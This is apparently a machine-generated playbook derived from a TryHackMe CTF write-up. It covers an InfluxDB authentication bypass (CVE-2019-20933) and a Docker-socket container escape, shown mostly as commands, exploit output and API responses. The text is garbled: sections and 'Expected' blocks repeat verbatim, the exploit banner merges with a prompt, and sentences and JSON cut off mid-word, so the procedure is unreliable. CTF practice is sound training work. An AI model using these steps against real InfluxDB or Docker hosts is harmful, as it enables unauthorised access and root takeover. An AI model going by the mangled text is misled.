# Sweettooth Inc.

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E462D42138AD0294`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/Sweettooth-Inc./README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Sweettooth-Inc./README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `authentication_bypass`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe Sweettooth Inc. room, there are tons of stuff that's worth learning! Without further ado, let's dive in.

## Concept

Welcome to my another writeup! In this TryHackMe Sweettooth Inc. room, there are tons of stuff that's worth learning! Without further ado, let's dive in.

## Objective

Reproduce the documented solution for Sweettooth Inc. and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- InfluxDB on Port 8086
- InfluxDB on Port 8086 (command 2)
- InfluxDB on Port 8086 (command 3)
- uzJk6Ry98d8C to root

## Tools

curl, socat, python, file, git, docker

## Phases

### analysis: InfluxDB on Port 8086

According to hacktricks, InfluxDB is an open-source time series database (TSDB) developed by the company InfluxData. We can first test the target's InfluxDB needs authentication or not: If it throws this error: ERR: unable to parse authentication credentials, which means it requrires credentials. However, we can bypass the authentication, as InfluxDB 1.3.0 is quite old, and it suffers an authentication bypass vulnerability before version 1.7.6 (CVE-2019-20933). Source: https://github.com/Lorenzo

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Sweettooth_Inc.]
└─# influx -host $RHOSTS -port 8086
Connected to http://{target_ip}:8086 version 1.3.0
InfluxDB shell version: 1.6.7~rc0
> use _internal
ERR: unable to parse authentication credentials
DB does not exist!

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Sweettooth_Inc.]
└─# python3 /opt/InfluxDB-Exploit-CVE-2019-20933/__main__.py

  _____        __ _            _____  ____    ______            _       _ _   
 |_   _|      / _| |          |  __ \|  _ \  |  ____|          | |     (_) |  
   | |  _ __ | |_| |_   ___  __ |  | | |_) | | |__  __  ___ __ | | ___  _| |_ 
   | | | '_ \|  _| | | | \ \/ / |  | |  _      path to username file (default: users.txt): o5yY6yya
Host vulnerable !!!

Databases:

1) _internal
2) creds
3) docker
4) tanks
5) mixer

.quit to exit

...
[o5yY6yya@{target_ip}] Database: 4

Starting InfluxDB shell - .back to go back
[o5yY6yya@{target_ip}/tanks] $
...
[o5yY6yya@{target_ip}/tanks] $ show measurements
{
    "results": [
        {

**Fallback:** If it throws this error: ERR: unable to parse authentication credentials, which means it requrires credentials.

### analysis: InfluxDB on Port 8086 (command 2)

According to hacktricks, InfluxDB is an open-source time series database (TSDB) developed by the company InfluxData. We can first test the target's InfluxDB needs authentication or not: If it throws this error: ERR: unable to parse authentication credentials, which means it requrires credentials. However, we can bypass the authentication, as InfluxDB 1.3.0 is quite old, and it suffers an authentication bypass vulnerability before version 1.7.6 (CVE-2019-20933). Source: https://github.com/Lorenzo

Documented artifact:
┌──(root🌸siunam)-[/opt]
└─# git clone https://github.com/LorenzoTullini/InfluxDB-Exploit-CVE-2019-20933.git

┌──(root🌸siunam)-[/opt]
└─# cd InfluxDB-Exploit-CVE-2019-20933;pip install -r requirements.txt

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Sweettooth_Inc.]
└─# python3 /opt/InfluxDB-Exploit-CVE-2019-20933/__main__.py

  _____        __ _            _____  ____    ______            _       _ _   
 |_   _|      / _| |          |  __ \|  _ \  |  ____|          | |     (_) |  
   | |  _ __ | |_| |_   ___  __ |  | | |_) | | |__  __  ___ __ | | ___  _| |_ 
   | | | '_ \|  _| | | | \ \/ / |  | |  _      path to username file (default: users.txt): o5yY6yya
Host vulnerable !!!

Databases:

1) _internal
2) creds
3) docker
4) tanks
5) mixer

.quit to exit

...
[o5yY6yya@{target_ip}] Database: 4

Starting InfluxDB shell - .back to go back
[o5yY6yya@{target_ip}/tanks] $
...
[o5yY6yya@{target_ip}/tanks] $ show measurements
{
    "results": [
        {

**Fallback:** If it throws this error: ERR: unable to parse authentication credentials, which means it requrires credentials.

### analysis: InfluxDB on Port 8086 (command 3)

According to hacktricks, InfluxDB is an open-source time series database (TSDB) developed by the company InfluxData. We can first test the target's InfluxDB needs authentication or not: If it throws this error: ERR: unable to parse authentication credentials, which means it requrires credentials. However, we can bypass the authentication, as InfluxDB 1.3.0 is quite old, and it suffers an authentication bypass vulnerability before version 1.7.6 (CVE-2019-20933). Source: https://github.com/Lorenzo

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Sweettooth_Inc.]
└─# curl http://$RHOSTS:8086/debug/requests
{
"o5yY6yya:127.0.0.1": {"writes":2,"queries":2}
}

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Sweettooth_Inc.]
└─# python3 /opt/InfluxDB-Exploit-CVE-2019-20933/__main__.py

  _____        __ _            _____  ____    ______            _       _ _   
 |_   _|      / _| |          |  __ \|  _ \  |  ____|          | |     (_) |  
   | |  _ __ | |_| |_   ___  __ |  | | |_) | | |__  __  ___ __ | | ___  _| |_ 
   | | | '_ \|  _| | | | \ \/ / |  | |  _      path to username file (default: users.txt): o5yY6yya
Host vulnerable !!!

Databases:

1) _internal
2) creds
3) docker
4) tanks
5) mixer

.quit to exit

...
[o5yY6yya@{target_ip}] Database: 4

Starting InfluxDB shell - .back to go back
[o5yY6yya@{target_ip}/tanks] $
...
[o5yY6yya@{target_ip}/tanks] $ show measurements
{
    "results": [
        {

**Fallback:** If it throws this error: ERR: unable to parse authentication credentials, which means it requrires credentials.

### analysis: uzJk6Ry98d8C to root

If you look at the ip a output, you'll see that the eth0 interface's IPv4 address is {target_ip}, which is a docker container IP. Also, the docker socket is world-writable: We also see there are 2 files in / directory: initializeandquery.sh: This script reveals that the port 8080 is being used for querying the InfluxDB docker container. We can use curl to see what the docker container doing: Armed with this information, we found the image name is sweettoothinc. To escape the docker container and

Documented artifact:
uzJk6Ry98d8C@35258b0ca129:/tmp/docker$ ls -lah /run/docker.sock 
srw-rw-rw- 1 root influxdb 0 Sep 11 06:00 /run/docker.sock

uzJk6Ry98d8C@35258b0ca129:/tmp/docker$ ls -lah /var/run/docker.sock 
srw-rw-rw- 1 root influxdb 0 Sep 11 06:00 /var/run/docker.sock

**Expected:** uzJk6Ry98d8C@35258b0ca129:/$ ls -lah
[...]
-rwxrwxr-x   1 root root   88 Jul  8  2017 entrypoint.sh
[...]
-rwxr-xr-x   1 root root 5.0K May 18  2021 initializeandquery.sh
...
uzJk6Ry98d8C@35258b0ca129:/$ curl http://localhost:8080/containers/json     
[{"Id":"35258b0ca129e66e69ce120aae8a10ca6712dca42d82524f519225db4c6a879a","Names":["/sweettoothinc"],"Image":"sweettoothinc:latest","ImageID":"sha256:26a697c0d00f06d8ab5cd16669d0b4898f6ad2c19c73c8f5e27231596f5bec5e","Command":"/bin/bash -c 'chmod a+rw /var/run/docker.sock && service ssh start & /bin/su uzJk6Ry98d8C -c '/initializeandquery.sh & /entrypoint.sh influxd''","Created":1662876080,"Ports":[{"IP":"0.0.0.0","PrivatePort":22,"PublicPort":2222,"Type":"tcp"},{"IP":"0.0.0.0","PrivatePort":8086,"PublicPort":8086,"Type":"tcp"}],"Labels":{},"State":"running","Status":"Up 2 hours","HostConfig":{"NetworkMode":"default"},"NetworkSettings":{"Networks":{"bridge":{"IPAMConfig":null,"Links":null,"Aliases":null,"NetworkID":"9466332e9b220d7487dc08e33a5174c35bc5d4296e4d6f92c3805c2738a07858","EndpointID":"0c81865e074ec08999becf5a71f95a3d13ad413741b3b062288723cdf526dcfa","Gateway":"{target_ip}","IPAddress":"{target_ip}","IP
...
uzJk6Ry98d8C@35258

### analysis: uzJk6Ry98d8C to root (command 2)

If you look at the ip a output, you'll see that the eth0 interface's IPv4 address is {target_ip}, which is a docker container IP. Also, the docker socket is world-writable: We also see there are 2 files in / directory: initializeandquery.sh: This script reveals that the port 8080 is being used for querying the InfluxDB docker container. We can use curl to see what the docker container doing: Armed with this information, we found the image name is sweettoothinc. To escape the docker container and

```bash
socat TCP-LISTEN:8080,reuseaddr,fork UNIX-CLIENT:/var/run/docker.sock &

# query each 5 seconds and write docker statistics to database
while true; do
  curl -o /dev/null -G http://localhost:8086/query?pretty=true --data-urlencode "q=show databases" --data-urlencode "u=o5yY6yya" --data-urlencode "p={Redacted}"
  sleep 5
  response="$(curl localhost:8080/containers/json)"
  containername=`(jq '.[0].Names' <<< "$response") | jq .[0] | grep -Eo "[a-zA-Z]+"`
  status=`jq '.[0].State' <<< "$response"`
  influx -username o5yY6yya -password {Redacted} -execute "insert into docker.autogen stats containername=\"$containername\",stats=\"$status\""
done
```

**Expected:** uzJk6Ry98d8C@35258b0ca129:/$ ls -lah
[...]
-rwxrwxr-x   1 root root   88 Jul  8  2017 entrypoint.sh
[...]
-rwxr-xr-x   1 root root 5.0K May 18  2021 initializeandquery.sh
...
uzJk6Ry98d8C@35258b0ca129:/$ curl http://localhost:8080/containers/json     
[{"Id":"35258b0ca129e66e69ce120aae8a10ca6712dca42d82524f519225db4c6a879a","Names":["/sweettoothinc"],"Image":"sweettoothinc:latest","ImageID":"sha256:26a697c0d00f06d8ab5cd16669d0b4898f6ad2c19c73c8f5e27231596f5bec5e","Command":"/bin/bash -c 'chmod a+rw /var/run/docker.sock && service ssh start & /bin/su uzJk6Ry98d8C -c '/initializeandquery.sh & /entrypoint.sh influxd''","Created":1662876080,"Ports":[{"IP":"0.0.0.0","PrivatePort":22,"PublicPort":2222,"Type":"tcp"},{"IP":"0.0.0.0","PrivatePort":8086,"PublicPort":8086,"Type":"tcp"}],"Labels":{},"State":"running","Status":"Up 2 hours","HostConfig":{"NetworkMode":"default"},"NetworkSettings":{"Networks":{"bridge":{"IPAMConfig":null,"Links":null,"Aliases":null,"NetworkID":"9466332e9b220d7487dc08e33a5174c35bc5d4296e4d6f92c3805c2738a07858","EndpointID":"0c81865e074ec08999becf5a71f95a3d13ad413741b3b062288723cdf526dcfa","Gateway":"{target_ip}","IPAddress":"{target_ip}","IP
...
uzJk6Ry98d8C@35258

### analysis: uzJk6Ry98d8C to root (command 3)

If you look at the ip a output, you'll see that the eth0 interface's IPv4 address is {target_ip}, which is a docker container IP. Also, the docker socket is world-writable: We also see there are 2 files in / directory: initializeandquery.sh: This script reveals that the port 8080 is being used for querying the InfluxDB docker container. We can use curl to see what the docker container doing: Armed with this information, we found the image name is sweettoothinc. To escape the docker container and

Documented artifact:
[
  {
    "Id": "35258b0ca129e66e69ce120aae8a10ca6712dca42d82524f519225db4c6a879a",
    "Names": [
      "/sweettoothinc"
    ],
    "Image": "sweettoothinc:latest",
    "ImageID": "sha256:26a697c0d00f06d8ab5cd16669d0b4898f6ad2c19c73c8f5e27231596f5bec5e",
    "Command": "/bin/bash -c 'chmod a+rw /var/run/docker.sock && service ssh start & /bin/su uzJk6Ry98d8C -c '/initializeandquery.sh & /entrypoint.sh influxd''",
    "Created": 1662876080,
    "Ports": [
      {
        "IP": "0.0.0.0",
        "PrivatePort": 22,
        "PublicPort": 2222,
        "Type": "tcp"
      },
      {
        "IP": "0.0.0.0",
        "PrivatePort": 8086,
        "PublicPort": 8086,
        "Type": "tcp"
      }
    ],
    "Labels": {},
    "State": "running",
    "Status": "Up 2 hours",
    "HostConfig": {
      "NetworkMode": "default"
    },
    "NetworkSettings": {
      "Networks": {
        "bridge": {
          "IPAMConfig": null,
          "Links": null,
          "Aliases": nu

**Expected:** uzJk6Ry98d8C@35258b0ca129:/$ ls -lah
[...]
-rwxrwxr-x   1 root root   88 Jul  8  2017 entrypoint.sh
[...]
-rwxr-xr-x   1 root root 5.0K May 18  2021 initializeandquery.sh
...
uzJk6Ry98d8C@35258b0ca129:/$ curl http://localhost:8080/containers/json     
[{"Id":"35258b0ca129e66e69ce120aae8a10ca6712dca42d82524f519225db4c6a879a","Names":["/sweettoothinc"],"Image":"sweettoothinc:latest","ImageID":"sha256:26a697c0d00f06d8ab5cd16669d0b4898f6ad2c19c73c8f5e27231596f5bec5e","Command":"/bin/bash -c 'chmod a+rw /var/run/docker.sock && service ssh start & /bin/su uzJk6Ry98d8C -c '/initializeandquery.sh & /entrypoint.sh influxd''","Created":1662876080,"Ports":[{"IP":"0.0.0.0","PrivatePort":22,"PublicPort":2222,"Type":"tcp"},{"IP":"0.0.0.0","PrivatePort":8086,"PublicPort":8086,"Type":"tcp"}],"Labels":{},"State":"running","Status":"Up 2 hours","HostConfig":{"NetworkMode":"default"},"NetworkSettings":{"Networks":{"bridge":{"IPAMConfig":null,"Links":null,"Aliases":null,"NetworkID":"9466332e9b220d7487dc08e33a5174c35bc5d4296e4d6f92c3805c2738a07858","EndpointID":"0c81865e074ec08999becf5a71f95a3d13ad413741b3b062288723cdf526dcfa","Gateway":"{target_ip}","IPAddress":"{target_ip}","IP
...
uzJk6Ry98d8C@35258

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/Sweettooth-Inc./README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Sweettooth-Inc./README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
